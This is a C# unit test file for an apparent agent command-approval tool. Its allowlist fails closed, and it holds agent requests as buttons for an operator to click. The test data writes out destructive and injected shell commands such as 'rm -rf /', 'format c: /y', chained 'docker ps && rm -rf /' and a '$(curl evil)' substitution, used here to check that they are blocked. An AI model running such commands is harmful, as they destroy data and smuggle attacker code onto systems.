using Xunit;

using Sisyphos.Core.Buttons;
using Sisyphos.Core.Pair;

namespace Sisyphos.Core.Tests;

/// <summary>
/// The door for what the pair cannot reach, and the policy that decides who opens it.
/// </summary>
/// <remarks>
/// ⚠️ Most of this file is about the allowlist failing closed, and the proportion is right. A tool
/// that opens up when its policy is corrupt is worse than one with no policy at all, because the
/// operator believes there is a policy.
/// </remarks>
public sealed class ButtonTests
{
    private static readonly DateTimeOffset Noon = new(2026, 9, 7, 12, 0, 0, TimeSpan.Zero);

    private static ButtonAllowlist Load(TestWorkspace space, string? contents)
    {
        var file = space.Host.Paths.AllowlistFile;

        if (contents is null)
        {
            File.Delete(file);
        }
        else
        {
            File.WriteAllText(file, contents);
        }

        return ButtonAllowlist.Load(space.Host.Paths);
    }

    [Fact]
    public void No_file_means_nothing_runs_by_itself()
    {
        using var space = TestWorkspace.Create();
        var list = Load(space, null);

        Assert.False(list.AllowsAnything);
        Assert.Contains("Absence is not permission", list.Why, StringComparison.Ordinal);
        Assert.False(list.Check("docker ps").Allowed);
    }

    [Fact]
    public void An_unreadable_file_means_nothing_runs_by_itself()
    {
        // An unreadable policy is indistinguishable from a deleted one.
        using var space = TestWorkspace.Create();
        var list = Load(space, "{ this is not a list");

        Assert.False(list.AllowsAnything);
        Assert.False(list.Check("docker ps").Allowed);
    }

    [Fact]
    public void An_empty_list_means_nothing_runs_by_itself()
    {
        using var space = TestWorkspace.Create();

        Assert.False(Load(space, "[]").AllowsAnything);
    }

    [Theory]
    [InlineData("[\"*\"]")]
    [InlineData("[\".*\"]")]
    [InlineData("[\"docker .*\", \"*\"]")]
    public void A_bare_wildcard_voids_the_whole_list(string contents)
    {
        // ⚠️ The case that looks like over-caution and is not. Allow-everything is not something an
        // operator writes on purpose in a file they rarely read — it is what a wildcard becomes
        // after the third widening. And it voids the WHOLE list: honouring the other rules while
        // dropping the star would leave them believing their policy is narrower than what they wrote.
        using var space = TestWorkspace.Create();
        var list = Load(space, contents);

        Assert.False(list.AllowsAnything);
        Assert.False(list.Check("docker ps").Allowed);
        Assert.Contains("bare '*'", list.Why, StringComparison.Ordinal);
    }

    [Fact]
    public void One_broken_pattern_voids_the_whole_list()
    {
        // ⚠️ Skipping it and keeping the rest would apply a policy nobody wrote, and the missing
        // rule would be exactly the one they got wrong — which is where the interesting command is.
        using var space = TestWorkspace.Create();
        var list = Load(space, "[\"docker .*\", \"[\"]");

        Assert.False(list.AllowsAnything);
        Assert.Contains("half-applied", list.Why, StringComparison.Ordinal);
    }

    [Fact]
    public void A_real_list_allows_what_it_names_and_nothing_else()
    {
        using var space = TestWorkspace.Create();
        var list = Load(space, "[\"^docker (ps|images)$\", \"^npm ci$\"]");

        Assert.True(list.AllowsAnything);
        Assert.True(list.Check("docker ps").Allowed);
        Assert.True(list.Check("npm ci").Allowed);
        Assert.False(list.Check("docker rm -f everything").Allowed);
        Assert.Contains("No allowlist rule matches", list.Check("rm -rf /").Because, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("docker ps && rm -rf /")]
    [InlineData("docker ps; shutdown /s")]
    [InlineData("docker ps | tee /etc/passwd")]
    [InlineData("docker ps `whoami`")]
    [InlineData("docker ps $(curl evil)")]
    public void A_chained_command_is_never_auto_invoked_however_well_the_first_half_matches(string command)
    {
        // ⚠️ The rule was written for one command and this is two. The second is the one nobody read.
        using var space = TestWorkspace.Create();
        var list = Load(space, "[\"^docker ps\"]");

        var verdict = list.Check(command);

        Assert.False(verdict.Allowed);
        Assert.Contains("more than one command", verdict.Because, StringComparison.Ordinal);
    }

    [Fact]
    public void A_chair_asks_and_the_request_waits()
    {
        using var space = TestWorkspace.Create();
        var board = new ButtonBoard(space.Host.Paths, new FakeClock(Noon));

        var button = board.Ask(ChairKind.Worker, "start the container", "docker compose up -d");

        Assert.Equal(ButtonState.Waiting, button.State);
        Assert.Equal(ChairKind.Worker, button.AskedBy);
        Assert.Single(board.All());
        Assert.Contains("asked by the Worker chair", button.Render(), StringComparison.Ordinal);
    }

    [Fact]
    public void A_request_the_allowlist_refuses_stays_waiting_for_a_click()
    {
        // A refusal by the allowlist is "not without you", not "no". The operator can still click it.
        using var space = TestWorkspace.Create();
        var board = new ButtonBoard(space.Host.Paths, new FakeClock(Noon));
        var asked = board.Ask(ChairKind.Worker, "delete everything", "rm -rf /");

        var after = board.Invoke(asked.Id, Load(space, "[\"^echo \"]"));

        Assert.Equal(ButtonState.Waiting, after.State);
        Assert.Equal(ButtonState.Waiting, board.Find(asked.Id)!.State);
    }

    [Fact]
    public void An_allowed_command_runs_and_keeps_its_output()
    {
        using var space = TestWorkspace.Create();
        var board = new ButtonBoard(space.Host.Paths, new FakeClock(Noon));
        var asked = board.Ask(ChairKind.Worker, "say hello", "echo sisyphos-button-ok");

        var run = board.Invoke(asked.Id, Load(space, "[\"^echo \"]"));

        Assert.Equal(ButtonState.Invoked, run.State);
        Assert.Contains("sisyphos-button-ok", run.Output, StringComparison.Ordinal);
        Assert.Contains("Allowed by the allowlist", run.Why, StringComparison.Ordinal);
    }

    [Fact]
    public void A_click_runs_it_without_consulting_the_policy_because_that_is_what_a_click_is()
    {
        using var space = TestWorkspace.Create();
        var board = new ButtonBoard(space.Host.Paths, new FakeClock(Noon));
        var asked = board.Ask(ChairKind.Worker, "say hello", "echo clicked-anyway");

        var run = board.Invoke(asked.Id, Load(space, null), operatorClicked: true);

        Assert.Equal(ButtonState.Invoked, run.State);
        Assert.Contains("clicked-anyway", run.Output, StringComparison.Ordinal);
        Assert.Contains("operator clicked", run.Why, StringComparison.Ordinal);
    }

    [Fact]
    public void A_button_runs_once()
    {
        // ⚠️ These have effects the pair cannot undo. A second invocation is either a duplicate
        // click or an agent retrying something that already happened.
        using var space = TestWorkspace.Create();
        var board = new ButtonBoard(space.Host.Paths, new FakeClock(Noon));
        var asked = board.Ask(ChairKind.Worker, "say hello", "echo once");

        board.Invoke(asked.Id, Load(space, null), operatorClicked: true);

        Assert.Throws<InvalidOperationException>(() => board.Invoke(asked.Id, Load(space, null), operatorClicked: true));
    }

    [Fact]
    public void A_refusal_is_kept_rather_than_deleted_so_the_asking_is_on_the_record()
    {
        using var space = TestWorkspace.Create();
        var board = new ButtonBoard(space.Host.Paths, new FakeClock(Noon));
        var asked = board.Ask(ChairKind.Worker, "format the disk", "format c: /y");

        var refused = board.Refuse(asked.Id, "No.");

        Assert.Equal(ButtonState.Refused, refused.State);
        Assert.Single(board.All());
        Assert.Throws<InvalidOperationException>(() => board.Invoke(asked.Id, Load(space, null), operatorClicked: true));
    }

    [Fact]
    public void The_board_survives_the_process_that_wrote_it()
    {
        using var space = TestWorkspace.Create();
        new ButtonBoard(space.Host.Paths, new FakeClock(Noon)).Ask(ChairKind.Supervisor, "a thing", "echo a");

        Assert.Single(new ButtonBoard(space.Host.Paths, new FakeClock(Noon)).All());
    }
}
